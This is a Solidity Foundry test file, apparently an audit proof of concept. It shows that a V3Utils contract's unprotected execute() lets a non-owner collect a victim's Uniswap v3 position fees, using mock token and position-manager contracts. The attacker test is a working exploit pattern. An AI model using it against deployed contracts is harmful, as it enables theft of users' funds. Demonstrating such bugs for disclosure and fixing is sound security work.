// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";

import "../src/transformers/V3Utils.sol";
import "../src/utils/Swapper.sol";
import "@openzeppelin/contracts/token/ERC20/IERC20.sol";

// --- Minimal mock ERC20 (no require/revert) ---
contract MockERC20 {
    string public name;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;

    constructor(string memory _name) {
        name = _name;
    }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

// --- Minimal mock Uniswap v3 NonfungiblePositionManager (no require/revert) ---
contract MockPositionManager is INonfungiblePositionManager {
    address public token0;
    address public token1;
    uint128 public posLiquidity;
    uint256 public fee0;
    uint256 public fee1;
    address public positionOwner;

    function configure(
        address _token0,
        address _token1,
        uint128 _liquidity,
        uint256 _fee0,
        uint256 _fee1,
        address _owner
    ) external {
        token0 = _token0;
        token1 = _token1;
        posLiquidity = _liquidity;
        fee0 = _fee0;
        fee1 = _fee1;
        positionOwner = _owner;
    }

    function positions(uint256)
        external
        view
        override
        returns (
            uint96,
            address,
            address,
            address,
            uint24,
            int24,
            int24,
            uint128,
            uint256,
            uint256,
            uint128,
            uint128
        )
    {
        return (0, address(this), token0, token1, uint24(3000), int24(0), int24(0), posLiquidity, 0, 0, 0, 0);
    }

    function ownerOf(uint256) external view override returns (address) {
        return positionOwner;
    }

    function permit(address, uint256, uint256, uint8, bytes32, bytes32) external override {}

    function mint(MintParams calldata)
        external
        payable
        override
        returns (uint256, uint128, uint256, uint256)
    {
        return (0, 0, 0, 0);
    }

    function increaseLiquidity(IncreaseLiquidityParams calldata)
        external
        payable
        override
        returns (uint128, uint256, uint256)
    {
        return (0, 0, 0);
    }

    function decreaseLiquidity(DecreaseLiquidityParams calldata)
        external
        payable
        override
        returns (uint256, uint256)
    {
        return (0, 0);
    }

    // Collect the position's uncollected fees to the requested recipient.
    function collect(CollectParams calldata params) external payable override returns (uint256, uint256) {
        uint256 a0 = fee0;
        uint256 a1 = fee1;
        fee0 = 0;
        fee1 = 0;
        if (a0 != 0) {
            MockERC20(token0).transfer(params.recipient, a0);
        }
        if (a1 != 0) {
            MockERC20(token1).transfer(params.recipient, a1);
        }
        return (a0, a1);
    }

    function safeTransferFrom(address, address, uint256) external override {}

    function safeTransferFrom(address, address, uint256, bytes calldata) external override {}
}

contract V3UtilsExecuteCallerTest is Test {
    V3Utils internal v3utils;
    MockPositionManager internal npm;
    MockERC20 internal token0;
    MockERC20 internal token1;

    address internal victim = address(0xBEEF);
    address internal attacker = address(0xA77ACC5);

    uint256 internal constant TOKEN_ID = 42;
    uint256 internal constant FEE0 = 5 ether;
    uint256 internal constant FEE1 = 3 ether;

    function setUp() public {
        token0 = new MockERC20("T0");
        token1 = new MockERC20("T1");
        npm = new MockPositionManager();

        // V3Utils is deployed pointing at the mock position manager.
        v3utils = new V3Utils(
            INonfungiblePositionManager(address(npm)),
            address(0xA),
            address(0xB),
            address(0)
        );

        // The victim owns the position; it has uncollected fees sitting in the manager.
        npm.configure(address(token0), address(token1), uint128(1 ether), FEE0, FEE1, victim);
        token0.mint(address(npm), FEE0);
        token1.mint(address(npm), FEE1);
    }

    function _withdrawInstructions(address recipient)
        internal
        view
        returns (V3Utils.Instructions memory instr)
    {
        instr.whatToDo = V3Utils.WhatToDo.WITHDRAW_AND_COLLECT_AND_SWAP;
        instr.targetToken = address(token0);
        instr.feeAmount0 = type(uint128).max; // collect ALL fees of token0
        instr.feeAmount1 = type(uint128).max; // collect ALL fees of token1
        instr.recipient = recipient;
        instr.deadline = block.timestamp + 1;
        instr.unwrap = false;
        // all other fields default to 0 / empty
    }

    // PROOF: an arbitrary caller (attacker) who is NOT the position owner drains the
    // victim's uncollected fees to themselves through the unprotected execute().
    function test_attackerStealsPositionFeesViaExecute() public {
        assertEq(npm.ownerOf(TOKEN_ID), victim); // precondition: attacker is not the owner
        assertEq(token0.balanceOf(attacker), 0);
        assertEq(token1.balanceOf(attacker), 0);

        V3Utils.Instructions memory instr = _withdrawInstructions(attacker);

        vm.prank(attacker);
        v3utils.execute(TOKEN_ID, instr);

        // On the vulnerable code the attacker now holds the victim's fees.
        // On a caller-validated version these balances stay zero.
        assertEq(token0.balanceOf(attacker), FEE0);
        assertEq(token1.balanceOf(attacker), FEE1);
    }

    // Sanity: the legitimate owner can withdraw their own position fees. Passes on
    // both the vulnerable and the fixed code (owner is always authorized).
    function test_ownerCanWithdrawOwnFees() public {
        V3Utils.Instructions memory instr = _withdrawInstructions(victim);

        vm.prank(victim);
        v3utils.execute(TOKEN_ID, instr);

        assertEq(token0.balanceOf(victim), FEE0);
        assertEq(token1.balanceOf(victim), FEE1);
    }
}
